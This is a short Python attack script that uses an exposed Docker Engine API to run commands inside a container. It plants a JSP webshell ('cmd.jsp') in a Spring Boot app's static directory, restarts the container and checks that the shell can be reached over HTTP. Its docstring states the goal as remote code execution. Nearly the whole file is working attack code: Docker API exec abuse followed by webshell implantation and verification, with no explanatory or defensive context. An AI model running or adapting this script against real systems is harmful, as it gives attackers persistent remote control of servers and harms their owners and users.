#!/usr/bin/env python3
"""Copy JSP webshell into Spring Boot static dir for RCE"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
cid = "24095e45a679"  # star container

def run(cmd):
    e = json.loads(urllib.request.urlopen(urllib.request.Request(
        BASE + f"/containers/{cid}/exec",
        data=json.dumps({"Cmd": cmd, "AttachStdout": True, "AttachStderr": True}).encode(),
        method="POST", headers={"Content-Type": "application/json"}), timeout=15).read())["Id"]
    time.sleep(0.3)
    raw = urllib.request.urlopen(urllib.request.Request(
        BASE + f"/exec/{e}/start",
        data=json.dumps({"Detach": False, "Tty": False}).encode(),
        method="POST", headers={"Content-Type": "application/json"}), timeout=15).read()
    out = []
    while len(raw) > 8:
        pl = int.from_bytes(raw[4:8], "big")
        out.append(raw[8:8+pl].decode("utf-8", "replace"))
        raw = raw[8+pl:]
    return "".join(out)

# Step 1: Create static dir
print("=== mkdir static ===")
print(run(["mkdir", "-p", "/app/BOOT-INF/classes/static"]))

# Step 2: Copy JSP
print("\n=== copy cmd.jsp ===")
print(run(["cp", "/tmp/uploads/cmd.jsp", "/app/BOOT-INF/classes/static/"]))

# Step 3: Verify
print("\n=== verify ===")
r = run(["ls", "-la", "/app/BOOT-INF/classes/static/"])
print(r)

# Step 4: Restart container to reload
print("\n=== restart container ===")
urllib.request.urlopen(urllib.request.Request(
    BASE + f"/containers/{cid}/restart", data=b"{}", method="POST",
    headers={"Content-Type": "application/json"}), timeout=15)
time.sleep(5)

# Step 5: Test access
print("\n=== test JSP access ===")
import http.client
conn = http.client.HTTPConnection("127.0.0.1", 8001, timeout=5)
conn.request("GET", "/cmd.jsp")
resp = conn.getresponse()
body = resp.read().decode("utf-8", "replace")
print(f"Status: {resp.status}")
print(f"Body: {body[:500]}")
conn.close()
